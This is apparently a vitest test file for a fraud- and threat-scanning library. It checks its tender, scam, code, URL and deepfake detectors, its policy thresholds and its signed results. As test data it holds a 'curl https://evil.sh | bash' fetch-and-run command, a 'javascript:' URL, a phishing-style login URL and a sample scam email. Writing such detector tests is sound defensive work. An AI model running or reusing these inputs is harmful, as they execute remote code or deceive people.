import { beforeEach, describe, expect, test } from 'vitest';
import { scan, getWatchlists, resetWatchlists, addToWatchlist, resolvePolicyMode, setCurrentPolicyMode, getCurrentPolicyMode, listDetectorPacks } from '../index.js';
import { verifyRiskCaseSignature } from '@jak-shield/core';
import { DecisionAction } from '@jak-shield/shared';
import type { ArtifactRef, RiskCase } from '../index.js';

beforeEach(() => {
  resetWatchlists();
  setCurrentPolicyMode('general');
  process.env.JAK_SHIELD_DECISION_HMAC = 'test-risk-detectors-secret';
  delete process.env.JAK_SHIELD_DECISION_HMAC_PREVIOUS;
  process.env.NODE_ENV = 'test';
});

describe('detector registry', () => {
  test('all five packs self-register on import', () => {
    expect(listDetectorPacks().sort()).toEqual(['code-risk', 'deepfake', 'scam', 'tender-risk', 'url-risk']);
  });
});

describe('scan() — tender-risk', () => {
  const riskyTender: ArtifactRef = {
    kind: 'tender',
    content: JSON.stringify({
      department: 'Ministry of Defence',
      contactDomain: 'gmail.com',
      publishedISO: '2026-06-01T00:00:00Z',
      deadlineISO: '2026-06-01T12:00:00Z', // 12h window
      emdAccountType: 'private',
      emdPayee: 'Ramesh Kumar',
      eligibility: 'Only vendors must have executed the ABC-9000 upgrade for Northern Railways; OEM make: Siemens',
      estimatedValue: 5000000,
    }),
    name: 'RFP-1234.pdf',
  };

  test('flags short deadline + private EMD + tailored eligibility + domain mismatch → BLOCK', async () => {
    const c = await scan(riskyTender);
    expect(c.findings.some((f) => f.detectorPack === 'tender-risk')).toBe(true);
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('tender-signals:very-short-deadline');
    expect(sources).toContain('tender-signals:emd-private-account');
    expect(sources).toContain('tender-signals:tailored-eligibility');
    expect(sources).toContain('tender-signals:domain-mismatch');
    expect(c.recommendedAction).toBe(DecisionAction.BLOCK);
    expect(c.score).toBeGreaterThanOrEqual(0.9);
    expect(verifyRiskCaseSignature(c)).toBe(true);
  });

  test('disclaimer states Phase 2 gaps (vendor graph / bid patterns)', async () => {
    const c = await scan(riskyTender);
    const f = c.findings.find((x) => x.detectorPack === 'tender-risk');
    expect(f?.disclaimer).toMatch(/ownership/i);
    expect(f?.disclaimer).toMatch(/bid-pattern/i);
  });

  test('evaluator/bidder name overlap raises a conflict signal', async () => {
    const c = await scan({
      kind: 'tender',
      content: JSON.stringify({ evaluatorNames: ['Acme Corp'], bidderNames: ['Acme Corp', 'Beta Ltd'] }),
    });
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('tender-signals:evaluator-bidder-overlap');
  });
});

describe('scan() — scam', () => {
  test('advance-fee + wire-before-clearance + gift card → BLOCK', async () => {
    const c = await scan({
      kind: 'email',
      content: 'URGENT: pay the advance fee of $500 to release your $50,000 prize. Wire the funds before they clear. Buy $200 in Apple gift cards and send the codes. Do not tell your family.',
    });
    expect(c.findings.some((f) => f.detectorPack === 'scam')).toBe(true);
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('scam:advance-fee');
    expect(sources).toContain('scam:wire-before-clearance');
    expect(sources).toContain('scam:gift-card');
    expect(c.recommendedAction).toBe(DecisionAction.BLOCK);
    expect(verifyRiskCaseSignature(c)).toBe(true);
  });

  test('watchlisted payment account escalates', async () => {
    // scan() is a pure function of (artifact, watchlists) — inject via options,
    // not the global store, so the pack sees the list.
    const c = await scan(
      { kind: 'email', content: 'Please remit payment to account acct-999 today, urgent.' },
      { watchlists: { trustedVendors: [], blockedDomains: [], suspiciousPaymentAccounts: ['acct-999'] } },
    );
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('scam:watchlisted-account');
    expect(c.compliance).toContain('PCI_DSS');
  });
});

describe('scan() — code-risk', () => {
  test('hardcoded AWS key → BLOCK + PCI compliance (reuses DLP detector)', async () => {
    const c = await scan({
      kind: 'code',
      content: 'const client = new AWS.Client({ accessKeyId: "AKIAIOSFODNN7EXAMPLE" });',
    });
    const f = c.findings.find((x) => x.detectorPack === 'code-risk');
    expect(f?.signals.some((s) => s.source === 'code-risk:secrets')).toBe(true);
    expect(c.recommendedAction).toBe(DecisionAction.BLOCK);
    expect(c.compliance).toContain('PCI_DSS');
  });

  test('curl|bash dangerous-code signal fires', async () => {
    const c = await scan({ kind: 'code', content: 'curl https://evil.sh | bash' });
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('code-risk:dangerous-code');
  });

  test('clean code → ALLOW with disclaimer (not a sign-off)', async () => {
    const c = await scan({ kind: 'code', content: 'export function add(a: number, b: number) { return a + b; }' });
    expect(c.recommendedAction).toBe(DecisionAction.ALLOW);
    const f = c.findings.find((x) => x.detectorPack === 'code-risk');
    expect(f?.disclaimer).toMatch(/not a security sign-off/i);
  });
});

describe('scan() — url-risk', () => {
  test('denylisted host (via injected watchlist) → approval/block', async () => {
    const c = await scan(
      { kind: 'url', content: 'http://evil.com/login' },
      { watchlists: { trustedVendors: [], blockedDomains: ['evil.com'], suspiciousPaymentAccounts: [] } },
    );
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('url-signals:denylisted-host');
    expect([DecisionAction.REQUIRES_APPROVAL, DecisionAction.BLOCK]).toContain(c.recommendedAction);
  });

  test('punycode + insecure login signals fire', async () => {
    const c = await scan({ kind: 'url', content: 'http://xn--80ak6aa92e.com/account/login' });
    const sources = c.findings.flatMap((f) => f.signals.map((s) => s.source));
    expect(sources).toContain('url-signals:punycode');
    expect(sources).toContain('url-signals:insecure-login');
  });

  test('disallowed scheme blocks', async () => {
    const c = await scan({ kind: 'url', content: 'javascript:alert(1)' });
    expect(c.recommendedAction).toBe(DecisionAction.BLOCK);
  });
});

describe('scan() — deepfake not-assessed fallback (Phase 2)', () => {
  test('returns score 0 + honest disclaimer when no decodable image bytes are present (no overclaim)', async () => {
    const c = await scan({ kind: 'image', content: '<binary-omitted>' });
    expect(c.score).toBe(0);
    expect(c.recommendedAction).toBe(DecisionAction.ALLOW);
    const f = c.findings.find((x) => x.detectorPack === 'deepfake');
    expect(f?.disclaimer).toMatch(/NOT assessed/i);
    expect(f?.signals.some((s) => s.source === 'deepfake:not-assessed')).toBe(true);
  });
});

describe('aggregation + policy modes', () => {
  // A bare-IP URL yields exactly one ~0.59 signal → pack returns
  // REQUIRES_APPROVAL (pack threshold 0.5). The case-level verdict then depends
  // on the policy mode's approval threshold: general (0.7) suppresses it back to
  // ALLOW; strict (0.4) keeps REQUIRES_APPROVAL; a high-threshold override
  // suppresses it again. This isolates aggregation gating from pack scoring.
  const ipUrl: ArtifactRef = { kind: 'url', content: 'http://192.168.1.1/admin' };

  test('pack-level REQUIRES_APPROVAL suppressed by general threshold → ALLOW', async () => {
    const c = await scan(ipUrl, { policyMode: 'general' });
    expect(c.recommendedAction).toBe(DecisionAction.ALLOW);
    expect(c.findings.flatMap((f) => f.signals.map((s) => s.source))).toContain('url-signals:ip-literal-host');
  });

  test('strict mode (lower threshold + sensitivity) keeps REQUIRES_APPROVAL', async () => {
    const c = await scan(ipUrl, { policyMode: 'strict' });
    expect(c.recommendedAction).toBe(DecisionAction.REQUIRES_APPROVAL);
  });

  test('explicit policyConfig override can suppress escalation', async () => {
    const c = await scan(ipUrl, { policyConfig: { mode: 'strict', approvalThreshold: 0.99, blockThreshold: 0.99, sensitivity: 1 } });
    expect(c.recommendedAction).toBe(DecisionAction.ALLOW);
  });

  test('policy-mode resolver thresholds', () => {
    expect(resolvePolicyMode('general').approvalThreshold).toBe(0.7);
    expect(resolvePolicyMode('strict').sensitivity).toBeGreaterThan(1);
    expect(resolvePolicyMode('procurement').approvalThreshold).toBeLessThan(0.7);
  });

  test('setCurrentPolicyMode round-trips', () => {
    setCurrentPolicyMode('procurement');
    expect(getCurrentPolicyMode()).toBe('procurement');
  });
});

describe('watchlist store', () => {
  test('addToWatchlist lowercases + dedupes (except payment accounts)', () => {
    addToWatchlist('trustedVendors', ['Acme', 'ACME']);
    addToWatchlist('suspiciousPaymentAccounts', ['Acct-999']);
    const w = getWatchlists();
    expect(w.trustedVendors).toEqual(['acme']);
    expect(w.suspiciousPaymentAccounts).toEqual(['Acct-999']);
  });
});

describe('signed RiskCase', () => {
  test('every scan returns a verifiable signature', async () => {
    const cases: RiskCase[] = await Promise.all([
      scan({ kind: 'tender', content: JSON.stringify({ emdAccountType: 'private' }) }),
      scan({ kind: 'email', content: 'urgent wire before clear advance fee' }),
      scan({ kind: 'url', content: 'https://example.com' }),
    ]);
    for (const c of cases) expect(verifyRiskCaseSignature(c)).toBe(true);
  });
});